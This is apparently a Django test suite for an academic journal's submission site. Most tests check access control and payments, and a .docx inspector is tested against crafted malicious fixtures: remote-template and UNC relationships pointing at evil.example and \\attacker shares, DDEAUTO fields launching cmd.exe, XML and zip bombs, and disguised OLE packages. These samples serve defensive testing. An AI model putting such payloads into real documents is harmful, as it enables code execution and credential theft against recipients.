import io
import os
import shutil
import tempfile
import unittest
import zipfile
from decimal import Decimal
from pathlib import Path
from unittest import mock

from django.core.cache import cache
from django.core.checks import run_checks
from django.core.exceptions import ImproperlyConfigured
from django.core.files.base import ContentFile
from django.core.files.uploadedfile import SimpleUploadedFile
from django.test import TestCase, override_settings
from django.urls import reverse

from accounts.models import User

from . import docx, payments
from .models import Payment, Submission
from .samples import (
    ole_object_xml,
    EQUATION3_CLSID, MATHTYPE_CLSID, PACKAGE_CLSID, build_docx, build_ole, ole_docx_parts,
)

S = Submission.Status
TEMP_MEDIA = tempfile.mkdtemp()


def upload(data, name="article.docx"):
    return SimpleUploadedFile(name, data)


def inspect_bytes(data):
    return docx.inspect(io.BytesIO(data), Submission.MIN_PAGES, Submission.MAX_PAGES)


def rezip(data, replace=None, add=None, drop=()):
    source = zipfile.ZipFile(io.BytesIO(data))
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as target:
        for info in source.infolist():
            if info.filename in drop:
                continue
            content = (replace or {}).get(info.filename, source.read(info.filename))
            target.writestr(info.filename, content)
        for name, content in (add or {}).items():
            target.writestr(name, content)
    return out.getvalue()


class Users:
    def make_users(self):
        def make(name, role, **extra):
            return User.objects.create_user(name, password="pass12345", role=role, **extra)

        self.author = make("author", User.Role.AUTHOR)
        self.other_author = make("other", User.Role.AUTHOR)
        self.secretary = make("secretary", User.Role.EXECUTIVE_SECRETARY)
        self.secretary2 = make("secretary2", User.Role.EXECUTIVE_SECRETARY)
        self.chief = make("chief", User.Role.CHIEF_EDITOR)
        self.reviewer = make("reviewer", User.Role.REVIEWER)
        self.other_reviewer = make("reviewer2", User.Role.REVIEWER)
        self.editor = make("editor", User.Role.EDITOR)
        self.admin_role = make("adminrole", User.Role.ADMIN)
        self.superuser = User.objects.create_superuser("root", password="pass12345")

    def make_submission(self, author=None, status=S.SECRETARY_CHECK, **fields):
        return Submission.objects.create(
            author=author or self.author, title="Статья", abstract="А", keywords="к", languages="ru",
            file=ContentFile(build_docx(9), name="Иванов_статья.docx"), pages=9, status=status, **fields,
        )



@override_settings(MEDIA_ROOT=TEMP_MEDIA, DOCX_RENDERER="off")
class FileAccessTests(Users, TestCase):
    @classmethod
    def tearDownClass(cls):
        super().tearDownClass()
        shutil.rmtree(TEMP_MEDIA, ignore_errors=True)

    def setUp(self):
        self.make_users()
        self.submission = self.make_submission()
        self.url = reverse("submission_file", args=[self.submission.pk])

    def get_as(self, user):
        self.client.force_login(user)
        return self.client.get(self.url)

    def test_media_folder_is_not_served(self):
        response = self.client.get("/media/" + self.submission.file.name)
        self.assertEqual(response.status_code, 404)
        self.client.force_login(self.author)
        self.assertEqual(self.client.get("/media/" + self.submission.file.name).status_code, 404)

    def test_file_name_is_random_and_hides_author_name(self):
        name = Path(self.submission.file.name).name
        self.assertNotIn("Иванов", self.submission.file.name)
        self.assertRegex(name, r"^[0-9a-f]{32}\.docx$")

    def test_guest_is_sent_to_login(self):
        response = self.client.get(self.url)
        self.assertEqual(response.status_code, 302)
        self.assertIn(reverse("login"), response.url)

    def test_author_downloads_as_attachment(self):
        response = self.get_as(self.author)
        self.assertEqual(response.status_code, 200)
        self.assertIn("attachment", response["Content-Disposition"])
        self.assertIn(f"article-{self.submission.pk}.docx", response["Content-Disposition"])
        self.assertEqual(response["Cache-Control"], "private, no-store")
        self.assertEqual(response["X-Content-Type-Options"], "nosniff")
        self.assertEqual(b"".join(response.streaming_content)[:2], b"PK")

    def test_other_author_gets_404(self):
        self.assertEqual(self.get_as(self.other_author).status_code, 404)

    def test_staff_can_download_submitted_article(self):
        for user in (self.secretary, self.chief, self.editor, self.admin_role, self.superuser):
            with self.subTest(user=user.username):
                self.assertEqual(self.get_as(user).status_code, 200)

    def test_reviewer_only_when_assigned(self):
        self.assertEqual(self.get_as(self.reviewer).status_code, 404)
        Submission.objects.filter(pk=self.submission.pk).update(status=S.PEER_REVIEW, reviewer=self.reviewer)
        self.assertEqual(self.get_as(self.reviewer).status_code, 200)
        self.assertEqual(self.get_as(self.other_reviewer).status_code, 404)

    def test_draft_file_is_only_for_author(self):
        Submission.objects.filter(pk=self.submission.pk).update(status=S.DRAFT)
        self.assertEqual(self.get_as(self.author).status_code, 200)
        for user in (self.secretary, self.chief, self.editor, self.admin_role, self.superuser):
            with self.subTest(user=user.username):
                self.assertEqual(self.get_as(user).status_code, 404)

    @override_settings(PROTECTED_MEDIA_ACCEL_PREFIX="/protected-media/")
    def test_nginx_mode_sends_x_accel_redirect(self):
        response = self.get_as(self.author)
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response["X-Accel-Redirect"], "/protected-media/" + self.submission.file.name)
        self.assertEqual(response.content, b"")

    def test_pages_link_to_protected_view(self):
        self.client.force_login(self.author)
        page = self.client.get(reverse("submission_detail", args=[self.submission.pk]))
        self.assertContains(page, self.url)
        self.assertNotContains(page, "/media/")

    def test_old_file_is_deleted_after_replacement(self):
        Submission.objects.filter(pk=self.submission.pk).update(status=S.REVISION)
        old_path = Path(self.submission.file.path)
        self.assertTrue(old_path.exists())
        self.client.force_login(self.author)
        with self.captureOnCommitCallbacks(execute=True):
            self.client.post(reverse("submission_edit", args=[self.submission.pk]), {
                "title": "Статья", "abstract": "А", "keywords": "к", "languages": ["ru"],
                "file": upload(build_docx(9)), "action": "draft",
            })
        self.submission.refresh_from_db()
        self.assertFalse(old_path.exists())
        self.assertTrue(Path(self.submission.file.path).exists())



@override_settings(MEDIA_ROOT=TEMP_MEDIA, DOCX_RENDERER="off")
class StaffAccessTests(Users, TestCase):
    def setUp(self):
        self.make_users()

    def open(self, user, submission):
        self.client.force_login(user)
        return self.client.get(reverse("editor_review", args=[submission.pk]))

    def queue(self, user):
        self.client.force_login(user)
        return list(self.client.get(reverse("editor_queue")).context["submissions"])

    def test_nobody_on_staff_opens_someone_elses_draft(self):
        draft = self.make_submission(status=S.DRAFT)
        for user in (self.secretary, self.chief, self.editor, self.reviewer, self.admin_role, self.superuser):
            with self.subTest(user=user.username):
                self.assertEqual(self.open(user, draft).status_code, 404)
                self.assertNotIn(draft, self.queue(user))

    def test_staff_member_cannot_handle_own_submission(self):
        own = self.make_submission(author=self.secretary)
        self.assertNotIn(own, self.queue(self.secretary))
        self.assertEqual(self.open(self.secretary, own).status_code, 404)
        self.client.force_login(self.secretary)
        self.client.post(reverse("editor_review", args=[own.pk]), {"action": "accept"})
        own.refresh_from_db()
        self.assertEqual(own.status, S.SECRETARY_CHECK)
        self.assertIn(own, self.queue(self.secretary2))
        self.client.force_login(self.secretary2)
        self.client.post(reverse("editor_review", args=[own.pk]), {"action": "accept"})
        own.refresh_from_db()
        self.assertEqual(own.status, S.ANTIPLAGIARISM)

    def test_admin_cannot_approve_own_submission(self):
        own = self.make_submission(author=self.admin_role, status=S.CHIEF_APPROVAL)
        self.client.force_login(self.admin_role)
        self.client.post(reverse("editor_review", args=[own.pk]), {"action": "accept", "price": "100"})
        own.refresh_from_db()
        self.assertEqual(own.status, S.CHIEF_APPROVAL)

    def test_author_cannot_be_assigned_as_own_reviewer(self):
        own = self.make_submission(author=self.reviewer, status=S.REVIEWER_ASSIGNMENT)
        self.client.force_login(self.chief)
        page = self.client.get(reverse("editor_review", args=[own.pk]))
        choices = list(page.context["form"].fields["reviewer"].queryset)
        self.assertNotIn(self.reviewer, choices)
        self.client.post(reverse("editor_review", args=[own.pk]), {"action": "accept", "reviewer": self.reviewer.pk})
        own.refresh_from_db()
        self.assertEqual((own.status, own.reviewer), (S.REVIEWER_ASSIGNMENT, None))

    def test_status_changed_by_someone_else_is_not_moved_twice(self):
        s = self.make_submission()
        self.client.force_login(self.secretary)
        url = reverse("editor_review", args=[s.pk])
        original_filter = Submission.objects.select_for_update

        def changed_meanwhile(*args, **kwargs):
            Submission.objects.filter(pk=s.pk).update(status=S.REJECTED)
            return original_filter(*args, **kwargs)

        with mock.patch.object(Submission.objects, "select_for_update", side_effect=changed_meanwhile):
            response = self.client.post(url, {"action": "accept"}, follow=True)
        self.assertContains(response, "Заявку уже изменил другой сотрудник")
        s.refresh_from_db()
        self.assertEqual(s.status, S.REJECTED)



@override_settings(DOCX_RENDERER="off")
class DocxSafetyTests(TestCase):
    def assertUnsafe(self, data, text):
        with self.assertRaises(docx.UnsafeDocx) as caught:
            inspect_bytes(data)
        self.assertIn(text, str(caught.exception))

    def test_normal_file_passes(self):
        check = inspect_bytes(build_docx(9))
        self.assertEqual((check.pages, check.warning), (9, ""))

    def test_not_a_zip(self):
        with self.assertRaises(docx.NotDocx):
            inspect_bytes(b"MZ\x90\x00 this is an exe")

    def test_zip_without_word_parts(self):
        with self.assertRaises(docx.NotDocx):
            inspect_bytes(rezip(build_docx(9), drop={"[Content_Types].xml"}))

    def test_macros_are_rejected(self):
        self.assertUnsafe(rezip(build_docx(9), add={"word/vbaProject.bin": b"\x00" * 100}), "макросы")
        types = build_docx(9, content_types_extra='<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>'
                           '<Override PartName="/x" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>')
        self.assertUnsafe(types, "макросы")

    def test_activex_is_rejected(self):
        self.assertUnsafe(rezip(build_docx(9), add={"word/activeX/activeX1.xml": "<x/>"}), "ActiveX")

    def test_ole_objects_are_rejected(self):
        self.assertUnsafe(rezip(build_docx(9), add={"word/embeddings/oleObject1.bin": b"\xd0\xcf\x11\xe0"}), "OLE")
        self.assertUnsafe(rezip(build_docx(9), add={"word/embeddings/payload.exe": b"MZ"}), "OLE")

    def test_chart_data_is_allowed(self):
        inspect_bytes(rezip(build_docx(9), add={"word/embeddings/Microsoft_Excel_Worksheet.xlsx": b"PK"}))

    def test_remote_template_is_rejected(self):
        rel = ('<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
               'Target="http://evil.example/template.dotm" TargetMode="External"/>')
        self.assertUnsafe(build_docx(9, document_rels_extra=rel), "внешние данные")

    def test_remote_image_is_rejected(self):
        rel = ('<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" '
               'Target="\\\\attacker\\share\\pixel.png" TargetMode="External"/>')
        self.assertUnsafe(build_docx(9, document_rels_extra=rel), "внешние данные")

    def test_web_links_are_allowed_but_file_links_are_not(self):
        link = ('<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" '
                'Target="{}" TargetMode="External"/>')
        inspect_bytes(build_docx(9, document_rels_extra=link.format("https://doi.org/10.1000/1")))
        inspect_bytes(build_docx(9, document_rels_extra=link.format("mailto:author@example.kg")))
        self.assertUnsafe(build_docx(9, document_rels_extra=link.format("file://attacker/share")), "ссылку недопустимого вида")
        self.assertUnsafe(build_docx(9, document_rels_extra=link.format("javascript:alert(1)")), "ссылку недопустимого вида")

    def test_dangerous_fields_are_rejected(self):
        for code in ('DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe"', 'INCLUDEPICTURE "http://evil.example/x.png"'):
            with self.subTest(code=code[:10]):
                field = f'<w:p><w:r><w:instrText xml:space="preserve"> {code} </w:instrText></w:r></w:p>'
                self.assertUnsafe(build_docx(9, body_extra=field), "поле Word")
        simple = '<w:p><w:fldSimple w:instr=" DDE cmd /c calc "><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>'
        self.assertUnsafe(build_docx(9, body_extra=simple), "поле Word")

    def test_harmless_fields_are_allowed(self):
        field = '<w:p><w:r><w:instrText xml:space="preserve"> PAGE </w:instrText></w:r></w:p>'
        inspect_bytes(build_docx(9, body_extra=field))

    def test_embedded_documents_are_rejected(self):
        self.assertUnsafe(build_docx(9, body_extra='<w:altChunk r:id="rId5"/>'), "вложенные документы")

    def test_xml_bomb_is_rejected(self):
        bomb = ('<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;">]>'
                '<w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">&lol2;</w:styles>')
        self.assertUnsafe(rezip(build_docx(9), replace={"word/styles.xml": bomb}), "XML")

    def test_xml_bomb_hidden_after_long_comment_is_rejected(self):
        padding = "<!--" + "x" * 5000 + "-->"
        bomb = ('<?xml version="1.0"?>' + padding + '<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;">]>'
                '<w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">&lol2;</w:styles>')
        self.assertUnsafe(rezip(build_docx(9), replace={"word/styles.xml": bomb}), "XML")

    def test_zip_bomb_is_rejected(self):
        self.assertUnsafe(rezip(build_docx(9), add={"word/media/huge.bin": b"\x00" * (20 * 1024 * 1024)}), "сжат")

    def test_too_many_parts(self):
        many = {f"customXml/item{i}.xml": "<a/>" for i in range(docx.MAX_ENTRIES)}
        self.assertUnsafe(rezip(build_docx(9), add=many), "слишком много частей")



WORD_DOCUMENT_CLSID = "00020906-0000-0000-C000-000000000046"
SETTINGS_RELS = (
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
    '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
    '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
    'Target="{}" TargetMode="External"/></Relationships>'
)


@override_settings(DOCX_RENDERER="off")
class MathTypeTests(TestCase):
    def assertUnsafe(self, data, text):
        with self.assertRaises(docx.UnsafeDocx) as caught:
            inspect_bytes(data)
        self.assertIn(text, str(caught.exception))

    def test_parser_reads_clsid_of_sample_objects(self):
        for clsid in (MATHTYPE_CLSID, EQUATION3_CLSID, PACKAGE_CLSID):
            self.assertEqual(docx.ole_root_clsid(build_ole(clsid)), clsid)
        self.assertIsNone(docx.ole_root_clsid(b"not an ole file" * 100))

    def test_mathtype_formulas_are_allowed(self):
        check = inspect_bytes(build_docx(9, **ole_docx_parts()))
        self.assertEqual((check.pages, check.warning), (9, ""))

    def test_mathtype_field_code_is_allowed(self):
        field = '<w:p><w:r><w:instrText xml:space="preserve"> EMBED Equation.DSMT4 </w:instrText></w:r></w:p>'
        inspect_bytes(build_docx(9, body_extra=ole_docx_parts()["body_extra"] + field,
                                 **{k: v for k, v in ole_docx_parts().items() if k != "body_extra"}))

    def test_many_inline_formulas_do_not_look_like_extra_pages(self):
        check = inspect_bytes(build_docx(9, **ole_docx_parts(count=120)))
        self.assertEqual((check.pages, check.warning), (9, ""))

    def test_old_equation_editor_is_rejected(self):
        self.assertUnsafe(build_docx(9, **ole_docx_parts(clsid=EQUATION3_CLSID, progid="Equation.3")), "Equation 3.0")

    def test_embedded_file_or_program_is_rejected(self):
        self.assertUnsafe(build_docx(9, **ole_docx_parts(clsid=PACKAGE_CLSID, progid="Package")), "OLE")

    def test_embedded_word_document_is_rejected(self):
        self.assertUnsafe(build_docx(9, **ole_docx_parts(clsid=WORD_DOCUMENT_CLSID, progid="Word.Document.8")), "OLE")

    def test_mathtype_name_with_other_object_inside_is_rejected(self):
        self.assertUnsafe(build_docx(9, **ole_docx_parts(clsid=PACKAGE_CLSID, progid="Equation.DSMT4")), "OLE")

    def test_mathtype_object_announced_as_other_program_is_rejected(self):
        self.assertUnsafe(build_docx(9, **ole_docx_parts(clsid=MATHTYPE_CLSID, progid="Package")), "OLE")

    def test_object_that_is_not_ole_is_rejected(self):
        parts = ole_docx_parts()
        parts["extra_parts"] = {"word/embeddings/oleObject1.bin": b"MZ\x90\x00" + b"\x00" * 600}
        self.assertUnsafe(build_docx(9, **parts), "OLE")

    def test_linked_object_is_rejected(self):
        self.assertUnsafe(build_docx(9, **ole_docx_parts(kind="Link")), "связанный с внешним файлом")

    def test_embed_field_for_other_program_is_rejected(self):
        field = '<w:p><w:r><w:instrText xml:space="preserve"> EMBED Package </w:instrText></w:r></w:p>'
        self.assertUnsafe(build_docx(9, body_extra=field), "OLE")

    def test_template_on_authors_computer_is_allowed(self):
        for target in ("file:///C:\\Users\\author\\Documents\\Шаблон статьи.dotx",
                       "C:\\Templates\\journal.dotx", "file:///Users/author/Templates/journal.dotx"):
            with self.subTest(target=target):
                inspect_bytes(build_docx(9, extra_parts={"word/_rels/settings.xml.rels": SETTINGS_RELS.format(target)}))

    def test_template_from_internet_or_network_is_rejected(self):
        for target in ("http://evil.example/t.dotm", "https://evil.example/t.dotm",
                       "\\\\attacker\\share\\t.dotm", "file:////attacker/share/t.dotm",
                       "file://attacker/share/t.dotm", "file:///\\\\attacker\\share\\t.dotm"):
            with self.subTest(target=target):
                self.assertUnsafe(build_docx(9, extra_parts={"word/_rels/settings.xml.rels": SETTINGS_RELS.format(target)}),
                                  "внешние данные")

    @unittest.skipUnless(docx.find_soffice(), "LibreOffice не установлен")
    @override_settings(DOCX_RENDERER="auto")
    def test_real_ole_file_from_libreoffice(self):
        import subprocess

        with tempfile.TemporaryDirectory() as tmp:
            source = Path(tmp) / "a.docx"
            source.write_bytes(build_docx(2))
            subprocess.run(
                [docx.find_soffice(), f"-env:UserInstallation={(Path(tmp) / 'p').as_uri()}", "--headless",
                 "--convert-to", "doc", "--outdir", tmp, str(source)],
                capture_output=True, timeout=120,
            )
            real_ole = (Path(tmp) / "a.doc").read_bytes()
        self.assertEqual(docx.ole_root_clsid(real_ole), WORD_DOCUMENT_CLSID)
        parts = ole_docx_parts(progid="Word.Document.8")
        parts["extra_parts"] = {"word/embeddings/oleObject1.bin": real_ole}
        self.assertUnsafe(build_docx(9, **parts), "OLE")



@override_settings(DOCX_RENDERER="off")
class PageCountTests(TestCase):
    def test_honest_file_uses_declared_pages(self):
        for pages in (1, 8, 9, 10, 25):
            with self.subTest(pages=pages):
                check = inspect_bytes(build_docx(pages))
                self.assertEqual((check.pages, check.warning), (pages, ""))
                self.assertEqual(check.estimated_display, pages)

    def test_long_file_with_faked_pages_is_caught(self):
        check = inspect_bytes(build_docx(30, declared=9))
        self.assertIsNone(check.pages)
        self.assertIn("указано 9 стр.", check.warning)
        self.assertIn("примерно 30 стр.", check.warning)

    def test_short_file_with_faked_pages_is_caught(self):
        check = inspect_bytes(build_docx(3, declared=9))
        self.assertIsNone(check.pages)
        self.assertIn("примерно 3 стр.", check.warning)

    def test_removed_pages_with_wrong_length_is_caught(self):
        check = inspect_bytes(build_docx(30, declared=None))
        self.assertIsNone(check.pages)
        self.assertIn("нет данных о числе страниц", check.warning)

    def test_removed_pages_with_normal_length_is_not_suspicious(self):
        check = inspect_bytes(build_docx(9, declared=None))
        self.assertEqual((check.pages, check.warning, check.estimated_display), (None, "", 9))

    def test_rendering_wins_over_metadata(self):
        with mock.patch.object(docx, "render_pages", return_value=15):
            check = inspect_bytes(build_docx(15, declared=9))
        self.assertEqual((check.pages, check.method), (15, "render"))
        self.assertIn("при вёрстке файла получилось 15 стр.", check.warning)

    def test_one_page_difference_between_word_and_libreoffice_is_forgiven(self):
        with mock.patch.object(docx, "render_pages", return_value=11):
            check = inspect_bytes(build_docx(10))
        self.assertEqual((check.pages, check.warning), (10, ""))

    def test_layout_details_change_the_estimate(self):
        base = inspect_bytes(build_docx(5)).estimated
        big_image = ('<w:p><w:r><w:drawing><wp:inline xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing">'
                     '<wp:extent cx="5000000" cy="8000000"/></wp:inline></w:drawing></w:r></w:p>')
        with_image = inspect_bytes(build_docx(5, body_extra=big_image * 3)).estimated
        self.assertGreater(with_image, base + 2)
        rows = "".join(f"<w:tr><w:tc><w:p><w:r><w:t>{i}</w:t></w:r></w:p></w:tc></w:tr>" for i in range(200))
        with_table = inspect_bytes(build_docx(5, body_extra=f"<w:tbl>{rows}</w:tbl>")).estimated
        self.assertGreater(with_table, base + 3)

    @unittest.skipUnless(docx.find_soffice(), "LibreOffice не установлен")
    @override_settings(DOCX_RENDERER="auto")
    def test_real_libreoffice_rendering(self):
        self.assertEqual(docx.render_pages(build_docx(9)), 9)
        check = inspect_bytes(build_docx(14, declared=9))
        self.assertEqual(check.pages, 14)
        self.assertIn("при вёрстке файла получилось 14 стр.", check.warning)


@override_settings(MEDIA_ROOT=TEMP_MEDIA, DOCX_RENDERER="off")
class PageTamperingFlowTests(Users, TestCase):
    def setUp(self):
        self.make_users()

    def send(self, data, url=None, action="send"):
        self.client.force_login(self.author)
        return self.client.post(url or reverse("submit"), {
            "title": "Статья", "abstract": "Аннотация", "keywords": "наука", "languages": ["ru"],
            "file": upload(data), "action": action,
        }, follow=True)

    def test_faked_file_reaches_secretary_with_warning(self):
        self.send(build_docx(30, declared=9))
        s = Submission.objects.get()
        self.assertEqual(s.status, S.SECRETARY_CHECK)
        self.assertIsNone(s.pages)
        self.assertEqual((s.pages_declared, s.pages_estimated), (9, 30))
        self.assertIn("указано 9 стр.", s.pages_warning)
        self.assertIn("указано 9 стр.", s.security_log)

        for checker in (self.secretary, self.chief):
            self.client.force_login(checker)
            page = self.client.get(reverse("editor_review", args=[s.pk]))
            self.assertContains(page, "Возможна попытка обойти проверку объёма")
            self.assertContains(page, "Журнал попыток обойти проверки файла")
        self.client.force_login(self.secretary)
        queue = self.client.get(reverse("editor_queue"))
        self.assertContains(queue, "возможна подделка числа страниц")

    def test_author_does_not_see_detection_details(self):
        self.send(build_docx(30, declared=9))
        s = Submission.objects.get()
        self.client.force_login(self.author)
        page = self.client.get(reverse("submission_detail", args=[s.pk]))
        self.assertNotContains(page, "попытка")
        self.assertNotContains(page, "примерно 30")

    def test_editor_does_not_see_page_warnings(self):
        self.send(build_docx(30, declared=9))
        s = Submission.objects.get()
        Submission.objects.filter(pk=s.pk).update(status=S.EDITING)
        self.client.force_login(self.editor)
        self.assertNotContains(self.client.get(reverse("editor_review", args=[s.pk])), "Возможна попытка")

    def test_honest_file_has_no_warning(self):
        self.send(build_docx(9))
        s = Submission.objects.get()
        self.assertEqual((s.pages, s.pages_warning, s.security_log), (9, "", ""))
        self.client.force_login(self.secretary)
        self.assertNotContains(self.client.get(reverse("editor_review", args=[s.pk])), "Возможна попытка")

    def test_rejected_attempt_on_existing_submission_is_logged(self):
        s = self.make_submission(status=S.REVISION)
        with mock.patch.object(docx, "render_pages", return_value=20):
            response = self.send(build_docx(20, declared=9), url=reverse("submission_edit", args=[s.pk]))
        self.assertContains(response, "В файле 20 стр.")
        s.refresh_from_db()
        self.assertEqual((s.status, s.pages), (S.REVISION, 9))
        self.assertIn("файл не принят", s.security_log)
        self.assertIn("получилось 20 стр.", s.security_log)

    def test_rejected_unsafe_file_on_existing_submission_is_logged(self):
        s = self.make_submission(status=S.REVISION)
        response = self.send(rezip(build_docx(9), add={"word/vbaProject.bin": b"x"}), url=reverse("submission_edit", args=[s.pk]))
        self.assertContains(response, "макросы")
        s.refresh_from_db()
        self.assertIn("проверкой безопасности", s.security_log)

    @override_settings(MAX_UPLOAD_MB=1)
    def test_file_size_limit(self):
        big = rezip(build_docx(9), add={"word/media/photo.png": os.urandom(1_200_000)})
        response = self.send(big)
        self.assertContains(response, "Файл больше 1 МБ")
        self.assertFalse(Submission.objects.exists())

    def test_abstract_length_limit(self):
        self.client.force_login(self.author)
        response = self.client.post(reverse("submit"), {
            "title": "Статья", "abstract": "а" * 5001, "keywords": "к", "languages": ["ru"],
            "file": upload(build_docx(9)), "action": "send",
        })
        self.assertContains(response, "5000")
        self.assertFalse(Submission.objects.exists())

    def test_check_files_command_flags_old_faked_files(self):
        from django.core.management import call_command

        s = self.make_submission()
        s.file.save("x.docx", ContentFile(build_docx(30, declared=9)), save=True)
        call_command("check_files", stdout=io.StringIO())
        s.refresh_from_db()
        self.assertIn("указано 9 стр.", s.pages_warning)
        self.assertIn("при перепроверке", s.security_log)



@override_settings(MEDIA_ROOT=TEMP_MEDIA, DOCX_RENDERER="off")
class PaymentSecurityTests(Users, TestCase):
    def setUp(self):
        self.make_users()
        self.submission = self.make_submission(status=S.AWAITING_PAYMENT, price=Decimal("3000"))

    @override_settings(PAYMENT_ALLOW_FAKE=False)
    def test_fake_provider_is_refused_without_permission(self):
        with self.assertRaises(ImproperlyConfigured):
            payments.get_provider()
        errors = [e.id for e in run_checks()]
        self.assertIn("journal.E002", errors)

    def test_fake_provider_allowed_in_development(self):
        self.assertTrue(payments.get_provider().is_fake)
        self.assertNotIn("journal.E002", [e.id for e in run_checks()])

    def test_payment_with_changed_price_is_not_confirmed(self):
        payment = payments.start_payment(self.submission)
        Submission.objects.filter(pk=self.submission.pk).update(price=Decimal("5000"))
        self.assertFalse(payments.confirm_payment(payment))
        payment.refresh_from_db()
        self.submission.refresh_from_db()
        self.assertEqual((payment.status, self.submission.status), (Payment.Status.PENDING, S.AWAITING_PAYMENT))

    def test_deploy_check_complains_about_fake_payments(self):
        errors = [e.id for e in run_checks(include_deployment_checks=True)]
        self.assertIn("journal.E003", errors)



class SecurityHeadersTests(TestCase):
    def test_headers_on_pages(self):
        response = self.client.get(reverse("home"))
        self.assertEqual(response["X-Frame-Options"], "DENY")
        self.assertEqual(response["X-Content-Type-Options"], "nosniff")
        self.assertEqual(response["Referrer-Policy"], "same-origin")
        csp = response["Content-Security-Policy"]
        self.assertIn("frame-ancestors 'none'", csp)
        self.assertIn("object-src 'none'", csp)
        self.assertIn("'nonce-", csp)

    def test_inline_script_has_nonce_from_header(self):
        response = self.client.get(reverse("home"))
        nonce = response["Content-Security-Policy"].split("'nonce-")[1].split("'")[0]
        self.assertContains(response, f'<script nonce="{nonce}">')


@override_settings(DOCX_RENDERER="off")
class HiddenContentTests(TestCase):
    def assertUnsafe(self, data, text):
        with self.assertRaises(docx.UnsafeDocx) as caught:
            inspect_bytes(data)
        self.assertIn(text, str(caught.exception))

    def test_ole_object_outside_embeddings_folder_is_checked(self):
        rel = ('<Relationship Id="rIdOle1" '
               'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" '
               'Target="media/oleObject1.bin"/>')
        data = build_docx(9, body_extra=ole_object_xml(), document_rels_extra=rel,
                          extra_parts={"word/media/oleObject1.bin": build_ole(PACKAGE_CLSID)})
        self.assertUnsafe(data, "OLE")

    def test_ole_object_disguised_as_picture_is_rejected(self):
        data = rezip(build_docx(9), add={"word/embeddings/image1.png": build_ole(PACKAGE_CLSID)})
        self.assertUnsafe(data, "OLE")

    def test_mathtype_object_outside_embeddings_folder_is_allowed(self):
        inspect_bytes(rezip(build_docx(9), add={"word/media/oleObject1.bin": build_ole(MATHTYPE_CLSID)}))

    def test_dtd_in_part_that_is_not_read_for_pages_is_rejected(self):
        bomb = '<?xml version="1.0"?><!--' + "x" * 5000 + '--><!DOCTYPE x [<!ENTITY a "aa">]><x>&a;</x>'
        self.assertUnsafe(rezip(build_docx(9), add={"word/footer1.xml": bomb}), "XML")

    def test_dtd_in_utf16_part_is_rejected(self):
        bomb = ('<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE x [<!ENTITY a "aa">]>'
                '<w:ftr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">&a;</w:ftr>')
        self.assertUnsafe(rezip(build_docx(9), add={"word/footer1.xml": bomb.encode("utf-16")}), "XML")

    def test_dangerous_field_in_utf16_part_is_rejected(self):
        footer = ('<?xml version="1.0" encoding="UTF-16"?>'
                  '<w:ftr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
                  '<w:p><w:r><w:instrText> DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc" </w:instrText></w:r></w:p>'
                  '</w:ftr>')
        self.assertUnsafe(rezip(build_docx(9), add={"word/footer1.xml": footer.encode("utf-16")}), "DDEAUTO")


@override_settings(DOCX_RENDERER="off", UPLOAD_MAX_PER_HOUR=3)
class UploadLimitTests(Users, TestCase):
    def setUp(self):
        cache.clear()
        self.make_users()

    def save(self):
        self.client.force_login(self.author)
        return self.client.post(reverse("submit"), {
            "title": "Статья", "abstract": "Аннотация", "keywords": "наука", "languages": ["ru"],
            "file": upload(build_docx(9)), "action": "save",
        })

    def test_too_many_uploads_are_refused_without_checking_file(self):
        for _ in range(3):
            self.assertEqual(self.save().status_code, 302)
        with mock.patch.object(docx, "inspect") as inspect:
            response = self.save()
        self.assertEqual(response.status_code, 429)
        inspect.assert_not_called()
        self.assertEqual(Submission.objects.filter(author=self.author).count(), 3)

    def test_limit_is_per_user(self):
        for _ in range(4):
            self.save()
        self.client.force_login(self.other_author)
        response = self.client.post(reverse("submit"), {
            "title": "Статья", "abstract": "Аннотация", "keywords": "наука", "languages": ["ru"],
            "file": upload(build_docx(9)), "action": "save",
        })
        self.assertEqual(response.status_code, 302)
